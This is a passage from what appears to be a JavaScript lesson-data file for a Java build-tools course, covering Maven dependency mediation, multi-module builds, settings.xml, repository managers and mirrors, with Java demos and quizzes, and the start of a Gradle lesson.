        'Small, frequent updates are cheaper than one large one every two years, and a security update is only quick if you are not five versions behind. *Semantic versioning* (major.minor.patch) says that only a new major version may break something. That is an intention, not a guarantee; only your tests say whether it holds.'],
      c: ['tip', 'Fixed versions plus an automatic pull request for each update.'], on: ['pom'], note: 'mvn versions:display-dependency-updates', m: ['3', '40', 'fixed'] },
    { tag: 'TRADE-OFF', n: 'Which tool?', h: 'Which means for which purpose',
      p: ['Most conflicts are solved by an existing BOM: use the one of your framework, and leave out versions. If an artifact is missing there, enter it in `dependencyManagement`. Only then come exclusions, and at the very end shading.',
        'Do not collect corrections: an entry “jackson 2.15.3 because of CVE-…” from three years ago now possibly **lowers** the version that your BOM would bring. Write the reason and the date next to it, and check these entries with every major update. `requireUpperBoundDeps` reports such leftovers.'],
      table: [['Goal', 'Means'], ['versions of a family fit', 'import the BOM'], ['force one version', '`dependencyManagement`'], ['remove an artifact', '`exclusion`'], ['not pass it on', '`optional` or `provided`'], ['two versions at once', 'shading'], ['check the rules', 'Enforcer plugin']],
      c: ['key', 'BOM → management → exclusion → shading. In this order.'], on: ['pom', 'core'], note: '<!-- CVE-2026-xxxx, remove with Boot 4.3 -->', m: ['3', '40', 'one per artifact'] },
    { tag: 'INTERVIEW', n: 'Interview', h: 'A favourite: “`NoSuchMethodError` in production”',
      p: ['Go through it as a story: *compiled against 2.0, at runtime 1.0. `dependency:tree -Dverbose` shows two paths, A was declared first, both at depth 2. I pin 2.0 in `dependencyManagement`, check that A works with it, and activate `requireUpperBoundDeps`, so that it does not happen again.* That answers five questions at once.',
        'Also prepare: scopes with an example for each; why JUnit does not end up in the JAR; the difference between `dependencies` and `dependencyManagement`; what a BOM is; how Gradle resolves conflicts; and why the *order* in a POM can be important. If asked about `provided` and Spring Boot: with an executable JAR there is no container that provides anything.'],
      c: ['tip', 'Give the diagnosis, the repair **and** the protection against repetition.'], on: ['pom', 'a', 'b', 'core'], f: [['pom', 'core', 'good', 'pinned: 2.0']], note: 'diagnosis → tree   ·   repair → management   ·   protection → enforcer', m: ['2', '3', '2.0'] },
    { tag: 'RECAP', n: 'Rules', h: 'Maven dependencies: the rules to remember',
      p: ['Narrowest scope. Declare what you import. Nearest wins, then first declared; management beats both. A BOM keeps families together.',
        'Look at the tree before you change anything, note the reason for each exclusion, and let the Enforcer check the result in every build.'],
      table: [['Term', 'In one sentence'], ['scope', 'when it is needed and whether it is passed on'], ['transitive', 'dependencies of your dependencies'], ['nearest wins', 'smallest depth, then order in the POM'], ['`dependencyManagement`', 'version if it occurs, adds nothing'], ['BOM', 'imported list of versions'], ['exclusion', 'cuts one path'], ['optional', 'not passed on']],
      c: ['key', 'You do not have dependencies. You have a tree of dependencies.'], on: ['pom', 'a', 'b', 'core'], note: 'mvn dependency:tree', m: ['few', 'many', 'one each'] },
  ],
  code: { title: 'JAVA', name: 'NearestWins.java', note: 'Maven’s mediation as a breadth-first search: swap two lines and another version wins.', src: `import java.util.*;

public class NearestWins {
    record Dep(String id, String version) {
        static Dep of(String s) { String[] p = s.split(":"); return new Dep(p[0], p[1]); }
        public String toString() { return id + ":" + version; }
    }
    static final Map<String, List<String>> POMS = Map.of(    // what each published POM declares
            "A:1", List.of("core:1.0"),
            "B:1", List.of("core:2.0", "util:5"),
            "util:5", List.of("core:3.0"));

    static Map<String, String> resolve(List<String> direct, Map<String, String> managed) {
        Map<String, String> chosen = new LinkedHashMap<>();
        Queue<List<Dep>> level = new ArrayDeque<>();
        level.add(direct.stream().map(Dep::of).toList());
        while (!level.isEmpty()) {
            for (Dep d : level.remove()) {                   // breadth first: smaller depth comes first
                String version = managed.getOrDefault(d.id(), d.version());
                String winner = chosen.putIfAbsent(d.id(), version);
                if (winner == null)
                    level.add(POMS.getOrDefault(d.id() + ":" + version, List.of()).stream().map(Dep::of).toList());
                else if (!winner.equals(version))
                    System.out.println("   " + d + " omitted for conflict with " + winner);
            }
        }
        return chosen;
    }

    public static void main(String[] args) {
        System.out.println("A before B: " + resolve(List.of("A:1", "B:1"), Map.of()));
        System.out.println("B before A: " + resolve(List.of("B:1", "A:1"), Map.of()));
        System.out.println("managed:    " + resolve(List.of("A:1", "B:1"), Map.of("core", "3.0")));
    }
}
`, out: `   core:2.0 omitted for conflict with 1.0
   core:3.0 omitted for conflict with 1.0
A before B: {A=1, B=1, core=1.0, util=5}
   core:1.0 omitted for conflict with 2.0
   core:3.0 omitted for conflict with 2.0
B before A: {B=1, A=1, core=2.0, util=5}
managed:    {A=1, B=1, core=3.0, util=5}` },
  codes: [{ title: 'XML', name: 'pom.xml', note: 'BOM, scopes without versions, a pinned version and an exclusion with a reason.', src: `<dependencyManagement>                              <!-- versions only, adds nothing -->
  <dependencies>
    <dependency>                                    <!-- own entry: beats every BOM -->
      <groupId>org.apache.commons</groupId>
      <artifactId>commons-text</artifactId>
      <version>1.15.0</version>
    </dependency>
    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-dependencies</artifactId>
      <version>4.2.1</version>
      <type>pom</type>
      <scope>import</scope>
    </dependency>
  </dependencies>
</dependencyManagement>

<dependencies>
  <dependency>                                      <!-- compile is the default -->
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-webmvc</artifactId>
  </dependency>
  <dependency>
    <groupId>org.postgresql</groupId>
    <artifactId>postgresql</artifactId>
    <scope>runtime</scope>                          <!-- nobody may import driver classes -->
  </dependency>
  <dependency>
    <groupId>com.shop</groupId>
    <artifactId>legacy-pdf</artifactId>
    <version>1.4.0</version>
    <exclusions>
      <exclusion>                                   <!-- we log through SLF4J (jcl-over-slf4j) -->
        <groupId>commons-logging</groupId>
        <artifactId>commons-logging</artifactId>
      </exclusion>
    </exclusions>
  </dependency>
  <dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-test</artifactId>
    <scope>test</scope>
  </dependency>
</dependencies>
` }, { title: 'JAVA', name: 'Scopes.java', note: 'Which scope does a transitive dependency get, and on which class path is it?', src: `import java.util.*;

public class Scopes {
    enum Scope {
        COMPILE(true, true, true), PROVIDED(true, true, false), RUNTIME(false, true, true), TEST(false, true, false);
        final boolean compile, test, run;
        Scope(boolean compile, boolean test, boolean run) { this.compile = compile; this.test = test; this.run = run; }

        /** you --this--> A --next--> B: the scope of B for you */
        Optional<Scope> then(Scope next) {
            if (next == PROVIDED || next == TEST) return Optional.empty();      // never passed on
            return Optional.of(this == COMPILE ? next : this);
        }
    }

    public static void main(String[] args) {
        for (Scope a : Scope.values()) {
            StringBuilder row = new StringBuilder(String.format("%-9s", a));
            for (Scope b : Scope.values()) row.append(String.format("%-10s", a.then(b).map(Scope::name).orElse("-")));
            System.out.println(row.toString().stripTrailing());
        }
        Scope driver = Scope.COMPILE.then(Scope.RUNTIME).orElseThrow();
        System.out.println("driver: compile=" + driver.compile + " run=" + driver.run);
    }
}
`, out: `COMPILE  COMPILE   -         RUNTIME   -
PROVIDED PROVIDED  -         PROVIDED  -
RUNTIME  RUNTIME   -         RUNTIME   -
TEST     TEST      -         TEST      -
driver: compile=false run=true` }],
  quiz: [['Which version wins in Maven if two transitive versions have the same depth?', ['The higher one', 'The one declared first', 'Both are loaded'], 1, 'Only distance and then order count, not the version number.'], ['Which scope suits a JDBC driver?', ['`runtime`', '`test`', '`provided`'], 0, 'Needed at runtime but not for compiling.'], ['What does an entry in `dependencyManagement` add to the class path?', ['The library', 'The library with all its dependencies', 'Nothing'], 2, 'It defines only the version in case the artifact occurs.']],
  cheat: ['Scopes: compile, provided, runtime, test; take the narrowest.', 'Only compile and runtime are passed on.', 'Conflict: nearest wins, then first declared; Gradle: highest wins.', '`dependencyManagement` = version if it occurs, also transitively.', 'BOM: `type pom`, `scope import`; first BOM wins, own entry beats BOMs.', '`mvn dependency:tree -Dverbose` shows what lost.', '`NoSuchMethodError` = another version than at compile time.', 'Exclusion removes a path, needs a comment.', 'Enforcer: `requireUpperBoundDeps`, `dependencyConvergence`, `bannedDependencies`.'],
}),
'maven-advanced': lesson({
  min: 25,
  learn: ['Configure plugins and bind goals with executions', 'Structure a multi-module project and read the reactor order', 'Tell inheritance and aggregation apart', 'Use profiles without making the artifact depend on them', 'Set up `settings.xml` with mirrors and credentials safely', 'Use Nexus or Artifactory: proxy, hosted and group repositories'],
  met: ['Modules built', 'Requests to', 'Credentials in'],
  boxes: [['parent', 'Parent POM', 'book', 'versions, plugins'], ['mods', 'Modules', 'grid', 'domain, app, web'], ['set', 'settings.xml', 'key', 'mirrors, passwords'], ['nexus', 'Nexus / Artifactory', 'server', 'the company’s cache']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'REACTOR', c: ['parent', 'domain', 'application', 'adapter-db', 'web'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'From one POM to a build for a whole team',
      p: ['One module, one POM: the basics are enough for that. Then the project is divided into five modules, integration tests need a container, the company has its own repository with a password, and somebody asks for “a different build for production”. Each of these wishes has an established answer in Maven, and at least one tempting wrong one.',
        'The answers are called *executions*, *multi-module*, `settings.xml` and *profiles*. The guiding idea for all of them: the same commit must give **the same artifact** everywhere, on your laptop and on the server, for test and for production.'],
      c: ['key', 'Build once, deploy everywhere. The environment must not change the artifact.'], on: ['parent'], dim: ['nexus'], note: 'one commit → one artifact → test, staging, production', m: ['1 → 5', 'Central', '–'] },
    { tag: 'THEORY', n: 'Plugins', h: 'Plugins: configuration and executions',
      p: ['`<configuration>` directly under the plugin applies to all its goals. An `<execution>` binds goals to a phase: `<id>`, `<phase>`, `<goals>`, and if necessary its own configuration. Many goals bring a default phase, so that `<phase>` may be omitted. If several goals are in the same phase, they run in the order of the POM.',
        '`<pluginManagement>` corresponds to `dependencyManagement`: versions and settings for the case that a module uses the plugin; it activates nothing. The most useful plugins: *compiler*, *surefire*, *failsafe*, *enforcer* (rules for the build), *jar/shade/spring-boot* (packaging), *jacoco* (coverage), *versions*. Without a plugin that fits, do not write shell commands into the POM with *exec*; put this step into the CI pipeline.'],
      c: ['key', '`pluginManagement` prepares, `plugins` activates.'], on: ['parent'], f: [['parent', 'mods', 'data', 'inherited']], note: '<execution> <goals> <goal>integration-test</goal> <goal>verify</goal> </goals> </execution>', m: ['1', 'Central', '–'] },
    { tag: 'THEORY', n: 'Multi-module', h: 'Multi-module: one checkout, several artifacts',
      p: ['A root POM with `<packaging>pom</packaging>` lists `<modules>`. `mvn verify` in the root builds all of them. Reasons for modules: a **border that the compiler guards** (the domain does not have Spring on its class path), several artifacts from one source (API client and server), or shorter builds, because only parts are built.',
        'Each module costs a POM and attention. A module per layer in a service with 30 classes is ceremony; packages and ArchUnit suffice. A good first division: `domain` without a framework, `app` with everything else. Maven 4 calls modules *subprojects* and can find them by itself; with version 3 they have to be listed.'],
      c: ['tip', 'A module is a hard border: what is not declared cannot be imported.'], on: ['parent', 'mods'], f: [['parent', 'mods', 'data', '<modules>']], note: '<packaging>pom</packaging> <modules> <module>domain</module> <module>web</module> </modules>', m: ['5', 'Central', '–'], hub: [['py', 'architecture-patterns']] },
    { tag: 'THEORY', n: 'Two relations', h: 'Inheritance and aggregation are two different things',
      p: ['**Inheritance**: the child names its `<parent>` and receives `groupId`, `version`, properties, `dependencyManagement`, `pluginManagement`. The direction is from the child to the parent; the parent does not know its children. **Aggregation**: the root lists `<modules>` and builds them together; the modules need not know about it.',
        'Usually one POM does both jobs, and so they are often confused. They can be separate: a company parent (`com.shop:shop-parent:12`) is inherited by a hundred projects without building them. If the parent is not in the directory above, write an empty `<relativePath/>`, so that Maven looks in the repository and not beside the project.'],
      table: [['', 'Inheritance', 'Aggregation'], ['Element', '`<parent>`', '`<modules>`'], ['Written in', 'the child', 'the root'], ['Effect', 'takes over settings', 'builds together'], ['Without the other', 'company parent', 'collective build']],
      c: ['key', '`<parent>` inherits settings, `<modules>` builds together.'], on: ['parent', 'mods'], f: [['mods', 'parent', 'data', '<parent>']], note: '<parent> <groupId>com.shop</groupId> <artifactId>shop-parent</artifactId> <version>12</version> <relativePath/> </parent>', m: ['5', 'Central', '–'] },
    { tag: 'CONCEPT', n: 'Reactor', h: 'The reactor: in which order is built?',
      p: ['Maven collects all modules and sorts them so that each is built **after** those it depends on. This part is called the *reactor*. The order in `<modules>` counts only among independent ones. A cycle is an error: “The projects in the reactor contain a cyclic reference”. The remedy is a third module with the common part.',
        'Building parts: `-pl web` only this module, `-am` (*also make*) also what it needs, `-amd` (*also make dependents*) also those that need it, `-rf :web` resume from there after a failure. `mvn verify -pl web` *without* `-am` takes the neighbours from the local repository, possibly in an old version. That is the source of the sentence “but I have corrected that!”. `-T 1C` builds independent modules in parallel.'],
      c: ['tip', 'Nearly always `-pl web -am`. Without `-am` you test against old neighbours.'], on: ['mods'], o: { mem: { hl: [1] } }, note: 'mvn verify -pl web -am -T 1C', m: ['5, sorted', 'Central', '–'] },
    { tag: 'CONCEPT', n: 'Version', h: 'One version for all modules, without editing twenty files',
      p: ['Each child repeats the version of the parent. `mvn versions:set -DnewVersion=2.2.0` changes it everywhere. Alternatively there are the **CI-friendly versions**: `<version>\${revision}</version>` with a property, and the pipeline passes `-Drevision=2.2.0-b417`. Only the names `revision`, `sha1` and `changelist` are allowed here.',
        'With Maven 3 you need the `flatten-maven-plugin` in addition, since otherwise the literal `\${revision}` ends up in the published POM, and nobody can use the artifact. Maven 4 replaces it by itself. Between modules of the same project write the version as `\${project.version}`, best of all once in the `dependencyManagement` of the root.'],
      c: ['warn', '`\${revision}` without flatten in Maven 3 publishes unusable POMs.'], on: ['parent', 'mods'], note: 'mvn deploy -Drevision=2.2.0-b417', m: ['5', 'Central', '–'] },
    { tag: 'CONCEPT', n: 'Profiles', h: 'Profiles, and what they must not do',
      p: ['A **profile** changes the build: additional plugins, dependencies, properties. It is activated with `-Pnative`, by a property, the JDK version, the operating system, or the existence of a file. `activeByDefault` has a trap: this profile switches itself **off** as soon as any other in the same POM is active. `mvn help:active-profiles` shows the state.',
        'Good purposes: slow tests, a native image, signing for publication. The classic **bad** one: `-Pprod` puts the production addresses into the JAR. Then there are several artifacts per commit, and the one that you tested is not the one that goes live. The configuration of an environment belongs **outside**: environment variables, Spring profiles, a config server.'],
      c: ['warn', 'Maven profile = how to build. Spring profile = how to run. Never mix them.'], bad: ['mods'], on: ['parent'], note: 'mvn verify -Pit     ✓          mvn package -Pprod     ✗', m: ['5', 'Central', '–'] },
    { tag: 'SOLUTION', n: 'settings.xml', h: '`settings.xml`: what belongs to you and not to the project',
      p: ['`pom.xml` is in Git and applies to everyone. `~/.m2/settings.xml` belongs to a **person or a server**: credentials (`<servers>`), mirrors (`<mirrors>`), proxies, own profiles. The link between them is the **id**: `<distributionManagement>` in the POM names a repository with the id `releases`, and the `<server>` with the same id supplies the password.',
        'A password never belongs in the POM, and not in plain text in a shared settings file either. In CI: `<password>\${env.NEXUS_TOKEN}</password>`, the secret comes from the CI system. `mvn --encrypt-password` of Maven 3 only obscures, since the key lies next to it; Maven 4 has a better procedure. Prefer short-lived tokens with few rights.'],
      c: ['key', 'POM: what. Settings: who and by which way. Linked by the id.'], on: ['set', 'parent'], f: [['parent', 'set', 'good', 'id: releases']], note: '<server> <id>releases</id> <username>ci</username> <password>\${env.NEXUS_TOKEN}</password> </server>', m: ['5', 'Central', 'settings, env'] },
    { tag: 'SOLUTION', n: 'Repository manager', h: 'Nexus and Artifactory: your own repository',
      p: ['Three types: **proxy** (a cache in front of Maven Central: each file is fetched once), **hosted** (your own artifacts, separate for releases and snapshots) and **group** (several of them under one address). Developers know only the group; what is behind it can be changed centrally.',
        'Benefits: builds work even if Central is not reachable; you see who uses what; a policy can block vulnerable versions or those that are only hours old; and own libraries have a place. The hosted release repository must **prohibit overwriting** (*disable redeploy*). Otherwise two different JARs exist with the same version, and the local copies of your colleagues never find out.'],
      table: [['Type', 'Content'], ['proxy', 'copies from Central'], ['hosted releases', 'own releases, cannot be overwritten'], ['hosted snapshots', 'own snapshots, are tidied up'], ['group', 'one address for everything']],
      c: ['tip', 'Never allow a release version to be uploaded a second time.'], on: ['nexus'], f: [['mods', 'nexus', 'good', 'one URL']], note: 'https://nexus.shop.example/repository/maven-group/', m: ['5', 'the group', 'settings, env'] },
    { tag: 'SOLUTION', n: 'Mirror', h: 'Mirrors: all roads lead through Nexus',
      p: ['`<mirror>` with `<mirrorOf>*</mirrorOf>` redirects **every** request to your group, even those for repositories that a transitive POM names. Without it, a dependency can quietly bring its own repository into play. `*,!internal` makes an exception, `central` redirects only Central.',
        'This also prevents **dependency confusion**: an attacker publishes `com.shop:billing-api:99.0` in a public repository, hoping that a build prefers it. With one group and a routing rule (“`com.shop.*` only from hosted”) the name can never come from outside. Since version 3.8.1 Maven also blocks repositories with plain `http://`, by a built-in mirror.'],
      c: ['key', '`mirrorOf *` plus a routing rule for your own groupId closes the side entrance.'], on: ['set', 'nexus'], f: [['set', 'nexus', 'good', 'mirrorOf *']], note: '<mirror> <id>nexus</id> <mirrorOf>*</mirrorOf> <url>https://nexus…/maven-group/</url> </mirror>', m: ['5', 'only Nexus', 'settings, env'] },
    { tag: 'CASE', n: 'Deploy', h: 'Publishing: `deploy`, and Maven Central',
      p: ['`mvn deploy` reads `<distributionManagement>`: versions with `-SNAPSHOT` go to the `snapshotRepository`, all others to the `repository`. Only CI should do this, from a clean checkout, after `verify`. In a multi-module build use `deployAtEnd` (standard in Maven 4), so that a failure in the last module does not leave half a release behind.',
        'For **Maven Central** more is required: a verified namespace (you prove that the domain is yours), sources and Javadoc JARs, licence, developer and SCM entries, and a PGP signature for each file. Uploads go through the *Central Portal*, which replaced the old OSSRH service in 2025. What has been published there can **not** be deleted. Check twice.'],
      c: ['warn', 'Maven Central forgets nothing. A published secret must be regarded as stolen.'], on: ['mods', 'nexus'], f: [['mods', 'nexus', 'good', 'deploy']], note: './mvnw -B deploy   # -B: batch mode for CI', m: ['5', 'only Nexus', 'settings, env'], hub: [['docker', 'ci-cd-docker']] },
    { tag: 'CASE', n: 'Enforcer', h: 'Rules for the build, and quick builds',
      p: ['The **Enforcer** plugin stops the build if a condition is violated: `requireMavenVersion`, `requireJavaVersion`, `requireUpperBoundDeps`, `bannedDependencies`, `requireReleaseDeps`. Such rules replace a page in the wiki which nobody reads. **Toolchains** separate the JDK that runs Maven from the one that compiles.',
        'If the build is slow, measure first. Usually it is the tests: run them in parallel, reuse Spring contexts, share containers. Then `-T 1C`, build only what is affected (`-pl … -am`), the Maven Daemon `mvnd` which stays in memory, and the *build cache extension*, which skips unchanged modules. In CI, store `~/.m2/repository` between runs.'],
      c: ['tip', 'Before you change the tool: how much of the build time is tests?'], on: ['parent', 'mods'], note: '<requireJavaVersion> <version>[25,)</version> </requireJavaVersion>', m: ['only affected', 'only Nexus', 'settings, env'] },
    { tag: 'TRADE-OFF', n: 'How much?', h: 'How much Maven is good for a project',
      p: ['A POM is code: duplicates, dead profiles and copied plugin blocks from 2014 cost just as much. Delete a plugin experimentally and see whether anybody misses it. Settings that repeat what is standard anyway should go. For company-wide things a parent or a BOM is good; a parent with 900 lines that forces everybody to use the same Checkstyle rules becomes a brake.',
        'The boundary to CI: the POM knows how to make an **artifact**. Building containers, deploying, sending notifications belong in the pipeline. It should be possible to run `./mvnw verify` on a new laptop after a checkout, without instructions. This sentence is the best acceptance test for your build.'],
      c: ['key', 'Checkout, `./mvnw verify`, green. If that needs an explanation, the build is not finished.'], dim: ['nexus'], on: ['parent'], note: 'git clone … && ./mvnw verify', m: ['as needed', 'only Nexus', 'settings, env'] },
    { tag: 'INTERVIEW', n: 'Interview', h: 'Typical questions about the everyday life of a team',
      p: ['*Parent or BOM?* A parent can also pass on plugins and properties, but there is only one; you can import as many BOMs as you like. *Where are the credentials?* In `settings.xml` under the same id, in CI from a secret. *How do you build only one module?* `-pl web -am`, and say why `-am`.',
        '*Why not a profile per environment?* Because then the tested artifact is not the delivered one. *What is Nexus for?* Cache, own artifacts, control. *What do you do about a cycle between modules?* Extract the common part or invert a dependency. *Which phase does Failsafe run in, and why two goals?* So that `post-integration-test` tidies up before `verify` lets the build fail.'],
      c: ['tip', 'For profiles always give the reason: one commit, one artifact.'], on: ['parent', 'mods', 'set', 'nexus'], f: [['parent', 'mods', 'data', '1'], ['set', 'nexus', 'good', '2'], ['mods', 'nexus', 'good', '3']], note: 'parent: 1, inherits everything   ·   BOM: many, versions only', m: ['-pl … -am', 'only Nexus', 'settings, env'] },
    { tag: 'RECAP', n: 'Rules', h: 'Maven advanced: the rules to remember',
      p: ['Management prepares, plugins act. `<parent>` inherits, `<modules>` builds together, the reactor sorts. Profiles change how you build, never where it will run.',
        'Secrets in the settings or the environment, one mirror for everything, releases cannot be overwritten, and only CI publishes.'],
      table: [['Term', 'Purpose'], ['execution', 'binds a goal to a phase'], ['`pluginManagement`', 'versions and settings in reserve'], ['reactor', 'order of the modules'], ['`-pl`, `-am`, `-amd`, `-rf`', 'build a part'], ['profile', 'variant of the build'], ['`settings.xml`', 'mirrors, credentials'], ['proxy, hosted, group', 'repository types'], ['Enforcer', 'rules in the build']],
      c: ['key', 'One commit, one artifact, one source for dependencies.'], on: ['parent', 'mods', 'set', 'nexus'], note: './mvnw verify -pl web -am', m: ['as needed', 'only Nexus', 'settings, env'] },
  ],
  code: { title: 'JAVA', name: 'Reactor.java', note: 'The order of the reactor, the options -pl, -am and -amd, and the error for a cycle.', src: `import java.util.*;

public class Reactor {
    static List<String> sort(Map<String, List<String>> deps) {      // depth first: dependencies before dependents
        List<String> order = new ArrayList<>();
        for (String m : deps.keySet()) visit(m, deps, order, new ArrayDeque<>());
        return order;
    }
    static void visit(String m, Map<String, List<String>> deps, List<String> order, Deque<String> path) {
        if (order.contains(m)) return;
        if (path.contains(m)) throw new IllegalStateException("cyclic reference: " + m + " <- " + path);
        path.push(m);
        for (String d : deps.get(m)) visit(d, deps, order, path);
        path.pop();
        order.add(m);
    }
    static List<String> select(Map<String, List<String>> deps, String module, boolean am, boolean amd) {
        Set<String> wanted = new HashSet<>(Set.of(module));
        List<String> order = sort(deps);
        if (amd) for (String m : order) if (!Collections.disjoint(deps.get(m), wanted)) wanted.add(m);
        if (am) for (String m : order.reversed()) if (wanted.contains(m)) wanted.addAll(deps.get(m));
        return order.stream().filter(wanted::contains).toList();
    }

    public static void main(String[] args) {
        Map<String, List<String>> deps = new LinkedHashMap<>();      // as listed in <modules>
        deps.put("web", List.of("app"));
        deps.put("db", List.of("app"));
        deps.put("app", List.of("domain"));
        deps.put("domain", List.of());
        System.out.println("reactor        " + sort(deps));
        System.out.println("-pl web        " + select(deps, "web", false, false));
        System.out.println("-pl web -am    " + select(deps, "web", true, false));
        System.out.println("-pl app -amd   " + select(deps, "app", false, true));
        deps.put("domain", List.of("db"));
        try { sort(deps); } catch (IllegalStateException e) { System.out.println(e.getMessage()); }
    }
}
`, out: `reactor        [domain, app, web, db]
-pl web        [web]
-pl web -am    [domain, app, web]
-pl app -amd   [app, web, db]
cyclic reference: app <- [db, domain, app, web]` },
  codes: [{ title: 'XML', name: 'pom.xml (root)', note: 'Root POM: modules, common versions, integration tests and rules.', src: `<project xmlns="http://maven.apache.org/POM/4.0.0">
  <modelVersion>4.0.0</modelVersion>
  <groupId>com.shop</groupId>
  <artifactId>shop</artifactId>
  <version>2.2.0-SNAPSHOT</version>
  <packaging>pom</packaging>

  <modules>                                         <!-- aggregation -->
    <module>domain</module>
    <module>app</module>
    <module>web</module>
  </modules>

  <dependencyManagement>
    <dependencies>
      <dependency>                                  <!-- modules refer to each other without a version -->
        <groupId>com.shop</groupId>
        <artifactId>domain</artifactId>
        <version>\${project.version}</version>
      </dependency>
    </dependencies>
  </dependencyManagement>

  <build>
    <plugins>
      <plugin>
        <groupId>org.apache.maven.plugins</groupId>
        <artifactId>maven-failsafe-plugin</artifactId>
        <version>3.7.0</version>
        <executions>
          <execution>                               <!-- *IT: run, tidy up, then evaluate -->
            <goals>
              <goal>integration-test</goal>
              <goal>verify</goal>
            </goals>
          </execution>
        </executions>
      </plugin>
      <plugin>
        <groupId>org.apache.maven.plugins</groupId>
        <artifactId>maven-enforcer-plugin</artifactId>
        <version>3.7.0</version>
        <executions>
          <execution>
            <goals><goal>enforce</goal></goals>
            <configuration>
              <rules>
                <requireJavaVersion><version>[25,)</version></requireJavaVersion>
                <requireUpperBoundDeps/>
              </rules>
            </configuration>
          </execution>
        </executions>
      </plugin>
    </plugins>
  </build>
</project>
` }, { title: 'XML', name: 'settings.xml', note: 'In ~/.m2, not in the project: one mirror for everything, the token comes from the environment.', src: `<settings xmlns="http://maven.apache.org/SETTINGS/1.0.0">
  <mirrors>
    <mirror>
      <id>nexus</id>
      <mirrorOf>*</mirrorOf>                        <!-- every request goes this way -->
      <url>https://nexus.shop.example/repository/maven-group/</url>
    </mirror>
  </mirrors>
  <servers>
    <server>
      <id>nexus</id>                                <!-- same id as the mirror -->
      <username>\${env.NEXUS_USER}</username>
      <password>\${env.NEXUS_TOKEN}</password>
    </server>
    <server>
      <id>releases</id>                             <!-- same id as in distributionManagement -->
      <username>\${env.NEXUS_USER}</username>
      <password>\${env.NEXUS_TOKEN}</password>
    </server>
  </servers>
</settings>
` }, { title: 'JAVA', name: 'Mirrors.java', note: 'How mirrorOf decides which way a request takes.', src: `import java.util.*;

public class Mirrors {
    static boolean matches(String mirrorOf, String repositoryId) {
        boolean result = false;
        for (String p : mirrorOf.split(",")) {
            p = p.strip();
            if (p.equals("!" + repositoryId)) return false;          // an exclusion always wins
            if (p.equals("*") || p.equals(repositoryId)) result = true;
        }
        return result;
    }
    static String route(Map<String, String> mirrors, String id, String url) {
        for (var m : mirrors.entrySet()) if (matches(m.getValue(), id)) return m.getKey();
        return url;
    }

    public static void main(String[] args) {
        Map<String, String> mirrors = new LinkedHashMap<>();
        mirrors.put("nexus", "*,!partner");
        System.out.println("central -> " + route(mirrors, "central", "https://repo.maven.apache.org/maven2"));
        System.out.println("evil    -> " + route(mirrors, "evil", "https://repo.evil.example"));
        System.out.println("partner -> " + route(mirrors, "partner", "https://repo.partner.example"));
        System.out.println("without mirror: " + route(Map.of(), "evil", "https://repo.evil.example"));
    }
}
`, out: `central -> nexus
evil    -> nexus
partner -> https://repo.partner.example
without mirror: https://repo.evil.example` }],
  quiz: [['What does `-am` add in `mvn verify -pl web -am`?', ['The modules that `web` needs', 'All modules', 'The modules that need `web`'], 0, '*Also make*. The reverse direction is `-amd`.'], ['What should a Maven profile **not** do?', ['Switch on slow tests', 'Put production settings into the artifact', 'Build a native image'], 1, 'Then the tested artifact would not be the delivered one.'], ['Where does the password for Nexus belong?', ['Into the `pom.xml`', 'Into the README', 'Into `settings.xml` or an environment variable'], 2, 'The link to the POM is the id of the server.']],
  cheat: ['Execution = goal + phase + configuration; `pluginManagement` only prepares.', '`<parent>` inherits, `<modules>` aggregates.', 'Reactor sorts by dependency; a cycle is an error.', '`-pl X -am` with what it needs, `-amd` with those that need it, `-rf :X` resume, `-T 1C` parallel.', 'Profiles for variants of the build, never for environments.', '`settings.xml`: mirrors, servers; id links to the POM; secrets from the environment.', 'Repository manager: proxy, hosted, group; no redeploy of releases.', '`mirrorOf *` and a routing rule against dependency confusion.', 'Enforcer rules: Java version, upper bounds, banned dependencies.'],
}),
'gradle': lesson({
  min: 25,
  learn: ['Read and write a `build.gradle.kts`', 'Explain tasks, the task graph and the three phases', 'Choose between `implementation`, `api`, `compileOnly` and `runtimeOnly`', 'Manage versions with a version catalog and platforms', 'Explain up-to-date checks, build cache and configuration cache', 'Use and protect the Gradle Wrapper'],
  met: ['Tasks run', 'Skipped', 'Phase'],
  boxes: [['script', 'build.gradle.kts', 'book', 'a Kotlin program'], ['graph', 'Task graph', 'grid', 'who needs whom'], ['work', 'Execution', 'gear', 'only what has changed'], ['cache', 'Build cache', 'disk', 'results by hash']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'TASKS', c: ['compileJava', 'processResources', 'classes', 'test', 'jar', 'build'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Why build again what has not changed?',
      p: ['Change one line in a README, run `mvn verify`: it compiles, tests, packs, five minutes. Nothing relevant has changed, but Maven does not know this, since a phase does not say what it reads and writes. **Gradle** (since 2008) starts here: each step declares its **inputs and outputs**, and whoever has the same inputs as last time is skipped.',
        'The second difference is the description. Instead of XML there is a **program**, in Kotlin (`build.gradle.kts`, the standard for new projects) or Groovy (`build.gradle`). That makes unusual things easy, and makes it possible to write a build that nobody understands any more. Gradle is the standard for Android and widespread in large Java projects.'],
      c: ['key', 'Gradle = graph of tasks with declared inputs and outputs. That is why it can skip.'], bad: ['work'], dim: ['cache'], note: '> Task :compileJava UP-TO-DATE', m: ['all', '0', '–'] },
    { tag: 'THEORY', n: 'The script', h: 'A first `build.gradle.kts`',
      p: ['`plugins { java }` brings nearly everything: the directory layout (the same as with Maven), tasks such as `compileJava`, `test`, `jar`, and the dependency configurations. `application` adds `run`, `java-library` the configuration `api`. `repositories { mavenCentral() }` must be stated; unlike in Maven, there is no default.',
        'In `settings.gradle.kts` are the project name and the subprojects. The **toolchain** defines the JDK for compiling and testing, independently of the one that runs Gradle. Version 9.9 of December 2026 itself needs a JVM from 17 to 27; with a toolchain you can still compile for Java 8. For tests, `useJUnitPlatform()` is required, otherwise JUnit 5 and 6 tests are not found.'],
      c: ['tip', 'Same layout and same repositories as Maven. Only the build description is different.'], on: ['script'], note: 'java { toolchain { languageVersion = JavaLanguageVersion.of(25) } }', m: ['–', '–', 'configuration'] },
    { tag: 'THEORY', n: 'Tasks', h: 'Tasks form a graph, not a list',
